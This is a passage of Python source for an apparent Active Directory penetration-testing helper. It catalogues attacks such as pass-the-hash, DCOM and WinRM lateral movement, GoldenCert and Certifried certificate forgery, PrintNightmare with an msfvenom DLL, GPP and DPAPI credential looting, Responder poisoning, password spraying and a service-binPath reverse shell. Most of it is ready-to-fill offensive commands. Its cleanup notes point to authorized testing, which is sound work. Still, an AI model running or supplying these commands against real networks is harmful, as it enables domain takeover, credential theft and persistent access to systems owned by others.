             "# Restricted Admin mode must be ON: reg query 'HKLM\\System\\CurrentControlSet\\Control\\Lsa' /v DisableRestrictedAdmin\n"
             "# If not, enable it remotely (needs admin): nxc smb {target_fqdn} -u <admin> -p <pass> -x 'reg add ... /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f'"),
            ('privesc-note', 'From RDP session: check local privesc paths',
             "# whoami /priv   -> SeImpersonate? -> Potato family (JuicyPotato, PrintSpoofer, GodPotato)\n"
             "# whoami /groups -> Backup Operators? -> see BackupOperators attack\n"
             "# systeminfo     -> check for missing patches -> winPEAS / local exploit suggester"),
        ],
    },
    followup=[
        'RDP = interactive desktop. Check whoami /priv for SeImpersonate -> Potato family.',
        'If not local admin: local privesc (winPEAS, PowerUp, SharpUp).',
        'If local admin: dump SAM/LSA (see AdminTo attack).',
    ],
    notes=['CanRDP ≠ local admin. You just have desktop access; privesc may still be needed.',
           'NLA (Network Level Authentication) requires valid creds BEFORE the session starts.',
           'RDP sessions are logged in Windows Event logs (4624 type 10).'],
)

A('CanPSRemote',
    severity='MEDIUM', category='Lateral movement',
    description='BloodHound "CanPSRemote" edge — your user can PSRemote/WinRM to the target (member of Remote Management Users).',
    where_to_find=[
        'BloodHound: "CanPSRemote" edge from your Owned user/group to a Computer node.',
        'Confirm: nxc winrm <HOST> -u <you> -p <pass>  -> "(Pwn3d!)" or "YOURUSER" (not admin, but can connect).',
    ],
    inputs_needed={
        '-t': 'Computer sAMAccountName (target host).',
        '--target-type': 'Computer.',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('confirm', 'Confirm WinRM access',
             "nxc winrm {target_fqdn} -u {attacker} -p '{password}'"),
            ('shell', 'Get a shell via evil-winrm',
             "evil-winrm -i {target_fqdn} -u {attacker} -p '{password}'"),
            ('shell-pth', 'ALT: evil-winrm with NT hash',
             "evil-winrm -i {target_fqdn} -u {attacker} -H <NT_HASH>"),
            ('shell-kerberos', 'ALT: Kerberos auth (avoid NTLM on the wire)',
             "impacket-getTGT '{domain}/{attacker}:{password}' -dc-ip {dc_ip}\n"
             "export KRB5CCNAME={attacker}.ccache\n"
             "evil-winrm -i {target_fqdn} -r {domain}"),
            ('privesc-note', 'Once on the box: check local privesc',
             "# whoami /priv   -> SeImpersonate? -> Potato family (JuicyPotato, PrintSpoofer, GodPotato)\n"
             "# whoami /groups -> what group landed you here? Same group may grant more elsewhere.\n"
             "# Check if you can read LAPS: bloodyAD ... get object {t_sam} --attr ms-Mcs-AdmPwd"),
        ],
    },
    followup=[
        'WinRM shell as non-admin -> local privesc (Potato if SeImpersonate, kernel exploit, etc.).',
        'If you ARE local admin (Pwn3d!): dump SAM/LSA (see AdminTo attack).',
    ],
    notes=['CanPSRemote ≠ local admin unless your group is also in local Administrators.',
           'evil-winrm is the go-to for Linux -> Windows WinRM. Port 5985 (HTTP) or 5986 (HTTPS).',
           'If WinRM is not running: cannot connect. Check: nxc winrm <HOST> -u <you> -p <pass>.'],
)

A('ExecuteDCOM',
    severity='HIGH', category='Lateral movement',
    description='BloodHound "ExecuteDCOM" edge — you can exec commands on target via DCOM (Distributed COM). '
                'Uses MMC20.Application, ShellBrowserWindow, or ShellWindows COM objects.',
    where_to_find=[
        'BloodHound: "ExecuteDCOM" edge from your Owned user/group to a Computer node.',
        'The user is in the local "Distributed COM Users" group on the target.',
    ],
    inputs_needed={
        '-t': 'Computer sAMAccountName (target host).',
        '--target-type': 'Computer.',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('dcomexec-mmc', 'impacket-dcomexec via MMC20 (default, most reliable)',
             "impacket-dcomexec -object MMC20 '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('dcomexec-shellbrowser', 'ALT: ShellBrowserWindow object',
             "impacket-dcomexec -object ShellBrowserWindow '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('dcomexec-shellwindows', 'ALT: ShellWindows object',
             "impacket-dcomexec -object ShellWindows '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('dcomexec-pth', 'PtH via DCOM',
             "impacket-dcomexec -object MMC20 -hashes :<NT_HASH> '{domain}/{attacker}'@{target_fqdn}"),
            ('dump', 'Dump creds from DCOM shell',
             "impacket-secretsdump '{domain}/{attacker}:{password}'@{target_fqdn}"),
        ],
    },
    followup=[
        'DCOM shell -> dump SAM/LSA, pivot further.',
        'If this is a DC -> secretsdump with -just-dc for all domain hashes.',
    ],
    notes=['DCOM uses port 135 (RPC mapper) + high ports. Firewall may block it.',
           'impacket-dcomexec is default Kali. Three COM objects available: MMC20 (most common), ShellBrowserWindow, ShellWindows.',
           'If all DCOM objects fail: try wmiexec or psexec instead (see AdminTo).'],
)

A('GoldenCert',
    severity='CRITICAL', category='AD CS / Persistence',
    description='Forge any certificate offline using a stolen CA private key. Equivalent to Golden Ticket for PKI. '
                'Once you hold the CA cert+key, forge a cert as any user, then PKINIT-auth for their hash/TGT.',
    where_to_find=[
        'PREREQ: SYSTEM/admin on the CA host to export the CA private key (from local cert store or certipy backup).',
        'OR: ESC5 path that gives you control of the CA host computer account.',
        'certipy-ad ca -u <DA>@<dom> -p <pass> -dc-ip <dc> -ca <CA> -backup  (exports ca.pfx)',
    ],
    inputs_needed={
        '--extra': 'ca-pfx=<path to stolen CA .pfx>  ca=<CA name>',
    },
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('backup-ca', 'STEP 1: Export the CA private key (needs SYSTEM/admin on CA host, or DA certipy backup)',
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -backup\n"
             "# OUTPUT: '{ca}.pfx' - this is the CA cert + private key. Guard it."),
            ('forge', 'STEP 2: Forge a cert as Administrator (offline, no DC contact needed)',
             "certipy-ad forge -ca-pfx '{ca}.pfx' -upn Administrator@{domain} -subject 'CN=Administrator,CN=Users,DC=<domain-parts>' -crl 'ldap://noop'\n"
             "# For strong-mapping DCs (KB5014754): add -sid <ADMIN_SID>\n"
             "# OUTPUT: administrator_forged.pfx"),
            ('auth', 'STEP 3: Auth with the forged cert -> TGT + NT hash',
             "certipy-ad auth -pfx administrator_forged.pfx -dc-ip {dc_ip} -ns {dc_ip}"),
            ('pth', 'STEP 4: PtH / shell',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
        ],
    },
    followup=[
        'GoldenCert is PERSISTENCE: valid until the CA cert expires (usually 5-20 years).',
        'Full remediation = rotate the CA private key (rebuild the PKI). Revoking forged certs does NOT help: '
        'the CA key is still in your hands.',
    ],
    notes=['PREREQ: you need the CA .pfx (admin on CA host, ESC5 path, or domain backup operator access).',
           'certipy-ad forge is offline (no DC/CA contact) - nothing to clean up, but document that the CA key was exfiltrated.',
           'Forged certs bypass all revocation: even if the admin rotates passwords, your forged cert still auths.',
           'GoldenCert is to ADCS what GoldenTicket is to Kerberos - ultimate persistence.'],
)

A('PrintNightmare',
    severity='CRITICAL', category='LPE / RCE',
    description='CVE-2021-34527 - abuse Print Spooler to load DLL as SYSTEM.',
    where_to_find=['Any Windows with Print Spooler + patched before 2021-11.'],
    inputs_needed={'--extra': 'target-host=<host>  dll-share=<\\\\kali\\share\\x.dll>'},
    target_format={'Computer': 'Target with Spooler'},
    commands={
        'Computer': [
            ('check', 'Spooler running?',
             "nxc smb {target} -u {attacker} -p '{password}' -M spooler\n"
             "# detection: nxc smb {target} -u {attacker} -p '{password}' -M printnightmare"),
            ('exploit', 'Load DLL as SYSTEM (cube0x0 CVE-2021-1675/34527 PoC)',
             "# INSTALL: git clone https://github.com/cube0x0/CVE-2021-1675   (then use the impacket fork it ships)\n"
             "# build the DLL: msfvenom -p windows/x64/exec CMD='...' -f dll -o payload.dll ; host it: sudo impacket-smbserver share ./ -smb2support\n"
             "python3 CVE-2021-1675.py '{domain}/{attacker}:{password}'@{target} '\\\\<KALI_IP>\\share\\payload.dll'"),
            ('invoke-nightmare', 'ALT: Local exploit (Windows foothold as low-priv)',
             "# INSTALL: git clone https://github.com/calebstewart/CVE-2021-1675 (Invoke-Nightmare.ps1)\n"
             "Invoke-Nightmare -NewUser 'hacker' -NewPassword 'Pwned123!' -DriverName 'PrintPwn'"),
            ('cleanup', 'CLEANUP: remove any local user / malicious driver the exploit created',
             "# if Invoke-Nightmare added a local admin: net user hacker /delete\n"
             "# remove the planted driver from C:\\Windows\\System32\\spool\\drivers\\... and restart Spooler\n"
             "# document the SYSTEM exec and any artifact dropped."),
        ],
    },
    followup=['SYSTEM shell on target.'],
    notes=['Patched by MS 2021-11. Spooler often disabled on DCs post-2021.',
           'CLEANUP: the local-user variant adds an account + loads a driver - remove both (last Option).'],
)


A('GPPPassword',
    severity='HIGH', category='Credential access',
    description='Group Policy Preferences stored passwords (MS14-025). cPassword in Groups.xml/Services.xml '
                'in SYSVOL is encrypted with a published AES key — any domain user can decrypt it.',
    where_to_find=[
        'SYSVOL: \\\\<DOMAIN>\\SYSVOL\\<DOMAIN>\\Policies\\*\\Machine\\Preferences\\Groups\\Groups.xml',
        'nxc smb {dc_ip} -u {attacker} -p \'{password}\' -M gpp_password',
        'Also check: Services.xml, ScheduledTasks.xml, DataSources.xml, Printers.xml in the same Preferences folder.',
    ],
    inputs_needed={'standard': 'Any authenticated domain user.'},
    target_format={'any': 'Not needed — searches SYSVOL automatically.'},
    commands={
        'any': [
            ('nxc-gpp', 'FASTEST: nxc gpp_password module (default Kali, searches all GPOs)',
             "nxc smb {dc_ip} -u {attacker} -p '{password}' -M gpp_password\n"
             "# If it finds cPassword values, it auto-decrypts and shows: username + plaintext password"),
            ('manual-find', 'MANUAL: search SYSVOL for cpassword (smbclient)',
             "smbclient //{dc_ip}/SYSVOL -U '{domain}/{attacker}%{password}' -c 'recurse;prompt;mget *Groups.xml *Services.xml *ScheduledTasks.xml *DataSources.xml *Printers.xml'"),
            ('decrypt', 'Decrypt cPassword value (gpp-decrypt, default Kali)',
             "# From the XML: <cpassword>edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ</cpassword>\n"
             "gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'\n"
             "# → plaintext password"),
            ('powerview', 'ALT: Windows foothold (PowerSploit)',
             "Get-GPPPassword\n"
             "# or: findstr /S /I cpassword \\\\{domain}\\SYSVOL\\{domain}\\Policies\\*.xml"),
        ],
    },
    followup=[
        'You got a cleartext password. USE IT:',
        "  nxc smb <SUBNET>/24 -u <GPP_USER> -p '<DECRYPTED_PW>'   # spray → (Pwn3d!)",
        "  evil-winrm -i <HOST> -u <GPP_USER> -p '<DECRYPTED_PW>'",
        'GPP users are often service accounts or local admins from old deployments.',
    ],
    notes=['MS14-025 (2014) patched creating NEW GPP passwords, but OLD ones linger in SYSVOL forever.',
           'The AES key is publicly known: 4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b',
           'Read-only (you just read SYSVOL files) — no cleanup needed.'],
)


A('DPAPI',
    severity='HIGH', category='Credential access',
    description='Windows Data Protection API. After compromising a host, decrypt stored credentials: '
                'browser passwords (Chrome/Edge/Firefox), WiFi keys, Windows Credential Manager, RDP saved '
                'creds, scheduled task passwords. Needs local admin OR the user password/NTLM.',
    where_to_find=[
        'Post-compromise: you are local admin on a host (AdminTo / shell).',
        'User masterkeys: C:\\Users\\<USER>\\AppData\\Roaming\\Microsoft\\Protect\\<SID>\\',
        'Credential blobs: C:\\Users\\<USER>\\AppData\\Local\\Microsoft\\Credentials\\',
        'Chrome: C:\\Users\\<USER>\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data',
    ],
    inputs_needed={
        '-s': 'Local admin on the target host.',
        '--extra': 'target-host=<HOST>',
    },
    target_format={'Computer': 'The compromised host.'},
    commands={
        'any': [
            ('secretsdump-dpapi', 'EASIEST: secretsdump dumps DPAPI secrets with SAM/LSA (default Kali)',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{target_fqdn}'\n"
             "# Look for [*] DPAPI_SYSTEM section and dpapi_machinekey / dpapi_userkey"),
            ('nxc-dpapi', 'nxc DPAPI modules (browser creds, credential manager)',
             "nxc smb {target_fqdn} -u {attacker} -p '{password}' --dpapi cookies\n"
             "nxc smb {target_fqdn} -u {attacker} -p '{password}' --dpapi credentials\n"
             "# Dumps Chrome/Edge cookies and Windows Credential Manager blobs"),
            ('impacket-dpapi', 'Manual: impacket-dpapi for specific blobs',
             "# 1) Dump the domain DPAPI backup key (needs DA on the DC):\n"
             "impacket-dpapi backupkeys -t {dc_ip} -u {attacker} -p '{password}'\n"
             "# 2) Decrypt a user masterkey with their password or the backup key:\n"
             "impacket-dpapi masterkey -file <MASTERKEY_FILE> -key <DPAPI_BACKUP_KEY>\n"
             "# 3) Decrypt credential blobs:\n"
             "impacket-dpapi credential -file <CREDENTIAL_FILE> -key <DECRYPTED_MASTERKEY>"),
            ('mimikatz-dpapi', 'ALT: Mimikatz on Windows foothold',
             "mimikatz.exe \"dpapi::cred /in:C:\\Users\\<USER>\\AppData\\Local\\Microsoft\\Credentials\\<BLOB>\" exit\n"
             "# needs the masterkey: sekurlsa::dpapi or dpapi::masterkey /in:<FILE> /password:<USER_PW>"),
            ('loot-locations', 'Common DPAPI-protected files to look for',
             "# Chrome/Edge passwords: C:\\Users\\*\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\n"
             "# WiFi profiles: netsh wlan show profile * key=clear (from shell, needs admin)\n"
             "# Credential Manager: C:\\Users\\*\\AppData\\Local\\Microsoft\\Credentials\\*\n"
             "# RDCMan.settings: C:\\Users\\*\\AppData\\Local\\Microsoft\\Remote Desktop Connection Manager\\RDCMan.settings\n"
             "# Scheduled tasks with stored creds: schtasks /query /v /fo LIST"),
        ],
    },
    followup=[
        'DPAPI decryption yields CLEARTEXT passwords for other accounts → spray them.',
        'Domain DPAPI backup key (from DA) decrypts ALL user masterkeys in the domain.',
        'Chrome/Edge passwords often contain admin portals, cloud creds, internal apps.',
    ],
    notes=['DPAPI needs either: (a) the user password/NTLM to decrypt their masterkey, or (b) the domain DPAPI backup key (DA-level).',
           'nxc --dpapi is the fastest path. impacket-dpapi for surgical extraction.',
           'Read-only (decrypts copies) — no AD changes, no cleanup needed.'],
)


A('PassTheHash',
    severity='HIGH', category='Lateral movement',
    description='You have an NT hash — use it directly for NTLM auth (no password, no Kerberos). '
                'The most basic lateral movement primitive. Distinct from OverpassTheHash (hash→TGT) '
                'and PassTheTicket (use a ccache).',
    where_to_find=[
        'You dumped hashes from: secretsdump, SAM/LSA, DCSync, shadow creds, Kerberoast+crack.',
        'The hash is 32 hex chars (e.g. 3bcdd818f7ec942ac91aa30d8db71927).',
    ],
    inputs_needed={
        '-t': 'Target host(s) to authenticate to.',
        '--extra': 'nt-hash=<32_HEX>  user=<SAMACCOUNTNAME>',
    },
    target_format={'Computer': 'Target host (IP or FQDN).'},
    commands={
        'any': [
            ('spray', 'STEP 1: Find where this hash gives you admin',
             "nxc smb <SUBNET>/24 -u {t_sam} -H <NT_HASH>   # look for (Pwn3d!)"),
            ('shell-winrm', 'STEP 2a: Shell via evil-winrm (port 5985)',
             "evil-winrm -i {target_fqdn} -u {t_sam} -H <NT_HASH>"),
            ('shell-wmiexec', 'STEP 2b: Shell via wmiexec',
             "impacket-wmiexec -hashes ':<NT_HASH>' '{domain}/{t_sam}@{target_fqdn}'"),
            ('shell-psexec', 'STEP 2c: Shell via psexec (noisy, creates a service)',
             "impacket-psexec -hashes ':<NT_HASH>' '{domain}/{t_sam}@{target_fqdn}'"),
            ('shell-smbexec', 'STEP 2d: Shell via smbexec (stealthier than psexec)',
             "impacket-smbexec -hashes ':<NT_HASH>' '{domain}/{t_sam}@{target_fqdn}'"),
            ('rdp-pth', 'STEP 2e: RDP with hash (needs RestrictedAdmin enabled on target)',
             "xfreerdp /v:{target_fqdn} /u:{t_sam} /pth:<NT_HASH> /d:{domain} /cert-ignore"),
            ('dump', 'STEP 3: Dump more creds from the shell',
             "impacket-secretsdump -hashes ':<NT_HASH>' '{domain}/{t_sam}@{target_fqdn}'"),
        ],
    },
    followup=[
        'PtH → shell → dump more hashes → spray them → chain to more hosts.',
        'If the hash is DA → secretsdump on DC with -just-dc → game over.',
        'If NTLM is blocked (SMB signing required) → OverpassTheHash (hash→TGT→Kerberos) instead.',
    ],
    notes=['PtH uses NTLM. If SMB signing is REQUIRED (default on DCs), psexec/smbexec may fail → use wmiexec or Kerberos.',
           'evil-winrm -H is the quietest PtH. psexec is noisiest (creates+starts a service).',
           '-hashes format for impacket: \':<NT_HASH>\' (LM part is empty, colon then NT hash).'],
)


A('Responder',
    severity='HIGH', category='Credential access / Poisoning',
    description='LLMNR / NBT-NS / mDNS poisoning — when a host fails DNS, it broadcasts the query. '
                'Responder answers and captures the NetNTLMv2 challenge/response → crack offline.',
    where_to_find=[
        'Network position: you are on the same subnet as target hosts.',
        'Triggers: a user types a wrong hostname, a stale share mapping, a scheduled task to a dead host.',
    ],
    inputs_needed={'--extra': 'interface=<tun0 or eth0>'},
    target_format={'any': 'Not needed — passive listening.'},
    commands={
        'any': [
            ('listen', 'Start Responder (default Kali)',
             "sudo responder -I tun0 -dwPv\n"
             "# -d = DHCP, -w = WPAD, -P = ProxyAuth, -v = verbose\n"
             "# Wait for a host to broadcast — hash appears as [+] NTLMv2-SSP hash captured"),
            ('force-trigger', 'Force a broadcast (if waiting is too slow): plant a file on a writable share',
             "# See NTLMTheft attack — plant a .lnk/.url/.scf on a writable share\n"
             "# Or: if you have a shell, trigger a lookup: net use \\\\DOESNOTEXIST\\share"),
            ('crack', 'Crack the captured NetNTLMv2 hash (hashcat)',
             "hashcat -m 5600 /usr/share/responder/logs/*.txt /usr/share/wordlists/rockyou.txt --force\n"
             "# Responder saves hashes in /usr/share/responder/logs/ or /opt/responder/logs/"),
            ('relay-instead', 'If hash won\'t crack — RELAY it instead (see NTLMRelay attack)',
             "# Stop Responder, start ntlmrelayx instead (they conflict on port 445):\n"
             "sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access -smb2support"),
        ],
    },
    followup=[
        'You cracked a NetNTLMv2 hash → you have a CLEARTEXT password. Spray it:',
        "  nxc smb <SUBNET>/24 -u <USER> -p '<CRACKED_PW>'",
        'If crack fails → relay the live auth (NTLMRelay) instead of cracking.',
    ],
    notes=['LLMNR/NBT-NS poisoning is PASSIVE (you answer broadcasts) — no AD mutation, no cleanup.',
           'Responder conflicts with ntlmrelayx on port 445 — run one at a time.',
           'hashcat -m 5600 = NetNTLMv2 (standard). -m 5500 = NetNTLMv1 (rare, easier to crack).'],
)


A('PasswordSpray',
    severity='HIGH', category='Credential access',
    description='Try one password against many users (avoids lockout). The #1 initial foothold '
                'in AD pentests. Common wins: user=password, Season+Year (Fall2024!), Company123!.',
    where_to_find=[
        'Start of any AD engagement — you need a first set of valid creds.',
        'User list: nxc smb {dc_ip} --users OR kerbrute userenum.',
        'Password policy: nxc smb {dc_ip} -u <any_user> -p <any_pass> --pass-pol (check lockout threshold).',
    ],
    inputs_needed={'--extra': 'userlist=<file>  password=<spray_password>'},
    target_format={'any': 'Not needed — sprays against the DC.'},
    commands={
        'any': [
            ('check-policy', 'FIRST: check password policy (lockout threshold!)',
             "nxc smb {dc_ip} -u {attacker} -p '{password}' --pass-pol\n"
             "# CRITICAL: 'Account Lockout Threshold' — if 5, spray at most 4 attempts per user per 30 min"),
            ('enum-users', 'Get user list (multiple methods)',
             "# With creds:\n"
             "nxc smb {dc_ip} -u {attacker} -p '{password}' --users | awk '{{print $5}}' > users.txt\n"
             "# Without creds (Kerberos user enum, no lockout):\n"
             "kerbrute userenum --dc {dc_ip} -d {domain} users.txt"),
            ('spray-nxc', 'Spray with nxc (default Kali)',
             "nxc smb {dc_ip} -u users.txt -p 'Fall2024!' --no-bruteforce --continue-on-success\n"
             "# --no-bruteforce = spray mode (1 pw vs all users), not brute (all pw vs each user)\n"
             "# --continue-on-success = don't stop at first hit"),
            ('spray-kerbrute', 'ALT: kerbrute (Kerberos-based, no lockout on pre-auth)',
             "kerbrute passwordspray --dc {dc_ip} -d {domain} users.txt 'Fall2024!'"),
            ('common-passwords', 'Common spray passwords to try',
             "# Season+Year: Spring2025! Summer2025! Fall2025! Winter2025!\n"
             "# Company name: Company123! Company2025!\n"
             "# user=password pairs:\n"
             "nxc smb {dc_ip} -u users.txt -p users.txt --no-bruteforce --continue-on-success"),
        ],
    },
    followup=[
        'Valid creds found! Next:',
        "  nxc smb <SUBNET>/24 -u <USER> -p '<PW>'  # find admin access",
        '  bloodhound-python -c ALL -u <USER> -p <PW> -d {domain} -ns {dc_ip}  # collect BH data',
        'Mark the user Owned in BloodHound → find attack paths.',
    ],
    notes=['ALWAYS check pass-pol FIRST — spraying past the lockout threshold locks accounts and alerts SOC.',
           'kerbrute pre-auth spray does NOT trigger lockout (Kerberos pre-auth failures ≠ logon failures).',
           'nxc --no-bruteforce is SPRAY mode. Without it, nxc tries ALL passwords per user (= brute force = lockout).'],
)


A('ServerOperators',
    severity='HIGH', category='Privileged group',
    description='Member of Server Operators can start/stop services on the DC and modify service '
                'binPath → change a service to run your command as SYSTEM → local admin on the DC.',
    where_to_find=[
        'BloodHound: member of "Server Operators" group.',
        'nxc ldap {dc_ip} -u {attacker} -p \'{password}\' -M groupmembership -o GROUP="Server Operators"',
    ],
    inputs_needed={'-s': 'Your user (member of Server Operators).'},
    target_format={'Computer': 'The DC (Server Operators have rights on DCs).'},
    commands={
        'Computer': [
            ('modify-service', 'Change a stoppable service binPath to add yourself as local admin',
             "# From a shell on the DC (evil-winrm / psexec):\n"
             "sc.exe config AppReadiness binPath= \"cmd /c net localgroup Administrators {attacker} /add\"\n"
             "sc.exe stop AppReadiness\n"
             "sc.exe start AppReadiness\n"
             "# Your user is now local admin on the DC"),
            ('alt-reverse-shell', 'ALT: change binPath to a reverse shell',
             "sc.exe config AppReadiness binPath= \"cmd /c powershell -e <BASE64_REVSHELL>\"\n"
             "sc.exe start AppReadiness"),
            ('cleanup', 'CLEANUP: restore the original service binPath',
             "sc.exe config AppReadiness binPath= \"C:\\Windows\\System32\\svchost.exe -k appmodel -p\"\n"
             "net localgroup Administrators {attacker} /delete"),
        ],
    },
    followup=['Local admin on DC → secretsdump → DCSync → game over.'],
    notes=['Server Operators can modify services on DCs. Pick a service that is STOPPED (AppReadiness is common).',
           'The service START may fail (error 1053) but the command STILL RUNS.',
           'MUTATES: adds your user to Administrators + changes service binPath → revert both (cleanup).'],
)


A('Certifried',
    severity='CRITICAL', category='AD CS / MAQ',
    description='CVE-2022-26923. Create a machine account (MAQ), change its dNSHostName to match a DC, '
                'then enroll a certificate — the cert maps to the DC, giving you DCSync.',
    where_to_find=[
        'Unpatched DCs (pre May-2022 KB5014754). Check: nxc smb {dc_ip} -u {attacker} -p \'{password}\'',
        'MAQ > 0: nxc ldap {dc_ip} -u {attacker} -p \'{password}\' -M maq',
        'AD CS with a machine-enrollment template (Machine/DomainController).',
    ],
    inputs_needed={'standard': 'Any domain user with MAQ > 0.'},
    target_format={'any': 'Not needed — targets the DC itself.'},
    commands={
        'any': [
            ('create-computer', 'STEP 1: Create a machine account',
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'EVIL$' -computer-pass 'Evil123!'"),
            ('change-dns', 'STEP 2: Change its dNSHostName to the DC hostname',
             "# Get DC hostname: nxc smb {dc_ip} → name:DC01\n"
             "bloodyAD -d {domain} -u EVIL$ -p 'Evil123!' --host {dc_ip} set object 'EVIL$' dNSHostName -v '{dc_fqdn}'"),
            ('enroll-cert', 'STEP 3: Enroll a machine certificate (it maps to the DC by DNS name)',
             "certipy-ad req -u 'EVIL$@{domain}' -p 'Evil123!' -dc-ip {dc_ip} -ns {dc_ip} -ca '<CA>' -template Machine"),
            ('auth', 'STEP 4: Auth with cert → get DC machine TGT + NT hash',
             "certipy-ad auth -pfx evil.pfx -dc-ip {dc_ip} -ns {dc_ip}"),
            ('dcsync', 'STEP 5: DCSync as the DC machine account',
             "impacket-secretsdump -hashes ':<DC_MACHINE_NT>' '{domain}/<DC_HOSTNAME>$@{dc_ip}' -just-dc"),
            ('cleanup', 'CLEANUP: delete the fake machine account',
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'EVIL$' -delete"),
        ],
    },
    followup=['DC machine hash → DCSync → all domain hashes → game over.'],
    notes=['Patched by KB5014754 (May 2022). Still common in labs.',
           'The dNSHostName change must be done as the machine account itself (EVIL$), not your user.',
           'If MAQ=0, you cannot create a computer — use another path.'],
)


A('ESC12',
    severity='HIGH', category='AD CS',
    description='CA private key stored on a YubiHSM or accessible via SYSTEM shell on the CA host. '
                'If you have admin/SYSTEM on the CA server, extract the CA key and forge any cert (GoldenCert).',
    where_to_find=[
        'certipy-ad find -vulnerable -stdout (look for CA Private Key on disk / extractable).',
        'You have SYSTEM/admin on the CA host (compromised via AdminTo, GPO, etc.).',
    ],
    inputs_needed={'--extra': 'ca=<CA>  ca-host=<CA_HOST>'},
    target_format={'CA': 'CA name'},
    commands={
        'CA': [
            ('extract', 'Extract CA private key from the CA host (needs SYSTEM on CA)',
             "certipy-ad ca -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} -ca '{ca}' -backup\n"
             "# → {ca}.pfx = CA cert + private key"),
            ('forge', 'Forge a cert as Administrator (offline, no DC contact)',
             "certipy-ad forge -ca-pfx '{ca}.pfx' -upn Administrator@{domain} -crl 'ldap://noop'"),
            ('auth', 'Auth with forged cert',
             "certipy-ad auth -pfx administrator_forged.pfx -dc-ip {dc_ip} -ns {dc_ip}"),
            ('pth', 'PtH as Administrator',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
        ],
    },
    followup=['Same as GoldenCert — persistence until CA key rotation.'],
    notes=['ESC12 = you have SYSTEM on the CA host and can extract its key. Same end result as GoldenCert.',
           'If the key is on a YubiHSM: you need the YubiHSM auth key to export it (harder).'],
)


A('ESC17',
    severity='HIGH', category='AD CS',
    description='Template with Server Authentication EKU + enrollee-supplied SAN. Enroll a TLS cert '
                'for any internal hostname → impersonate that server (MITM). Chain with AddDnsRecord + WSUS '
                'for code execution.',
    where_to_find=[
        'certipy-ad find -vulnerable -stdout (template with Server Auth EKU + SAN enabled).',
    ],
    inputs_needed={'--extra': 'template=<name>  ca=<CA>  target-host=<INTERNAL_FQDN>'},
    target_format={'CertTemplate': 'Template name'},
    commands={
        'CertTemplate': [
            ('request', 'Request a TLS cert for a target hostname (e.g. WSUS server)',
             "certipy-ad req -u {attacker}@{domain} -p '{password}' -dc-ip {dc_ip} -ns {dc_ip} \\\n"
             "    -ca '{ca}' -template '{template}' -dns '<TARGET_FQDN>'"),
            ('mitm', 'Use the cert for TLS interception (e.g. WSUS MITM)',
             "# If the target is a WSUS server using HTTP:\n"
             "# 1) Add a DNS record pointing the WSUS hostname to your IP (see AddDnsRecord)\n"
             "# 2) Run a TLS proxy with the forged cert\n"
             "# 3) Inject a malicious update (see WSUS attack)"),
        ],
    },
    followup=['Server impersonation → MITM → code execution on clients.'],
    notes=['ESC17 is about SERVER impersonation, not user impersonation like ESC1.',
           'Most impactful when chained with WSUS or SCCM MITM.'],
)


A('PassTheCert',
    severity='HIGH', category='AD CS / Lateral',
    description='Use a certificate for LDAP schannel authentication when PKINIT fails. '
                'passthecert.py authenticates over LDAPS with a cert → modify AD objects (add to groups, '
                'DCSync rights, shadow creds). Bypass for when certipy-ad auth (PKINIT) is blocked.',
    where_to_find=[
        'You have a .pfx cert but certipy-ad auth gives PKINIT errors (KDC has no PKINIT support).',
        'ESC1-ESC16 gave you a cert but PKINIT is disabled on the DC.',
    ],
    inputs_needed={'--extra': 'pfx-file=<PATH_TO_PFX>'},
    target_format={'any': 'Not needed — authenticates to LDAPS on DC.'},
    commands={
        'any': [
            ('install', 'Install passthecert.py',
             "git clone https://github.com/AlmondOffSec/PassTheCert && cd PassTheCert/Python"),
            ('elevate', 'Add DCSync rights via LDAP schannel cert auth',
             "python3 passthecert.py -crt <CERT.crt> -key <CERT.key> -dc-ip {dc_ip} -domain {domain} \\\n"
             "    -action modify_user -target {attacker} -elevate"),
            ('add-to-group', 'ALT: Add yourself to Domain Admins',
             "python3 passthecert.py -crt <CERT.crt> -key <CERT.key> -dc-ip {dc_ip} -domain {domain} \\\n"
             "    -action add_user_to_group -target {attacker} -group 'Domain Admins'"),
            ('shadow-cred', 'ALT: Write shadow credentials on a target',
             "python3 passthecert.py -crt <CERT.crt> -key <CERT.key> -dc-ip {dc_ip} -domain {domain} \\\n"
             "    -action write_shadow_creds -target <TARGET>"),
            ('extract-keys', 'Convert .pfx to .crt + .key (needed by passthecert)',
             "certipy-ad cert -pfx <FILE>.pfx -nokey -out cert.crt\n"
             "certipy-ad cert -pfx <FILE>.pfx -nocert -out cert.key"),
        ],
    },
    followup=['DCSync rights granted → impacket-secretsdump → game over.',
              'Or: shadow creds written → certipy-ad shadow auto → NT hash.'],
    notes=['PassTheCert bypasses PKINIT by using the cert over LDAPS (schannel) instead of Kerberos.',
           'Needs LDAPS (port 636) accessible on the DC.',
           'MUTATES AD objects (ACLs, group membership, shadow creds) → cleanup needed.'],
)


A('NTLMv1Downgrade',
    severity='HIGH', category='Credential access',
    description='Force NTLMv1 authentication (instead of NTLMv2) → the response can be cracked to the '
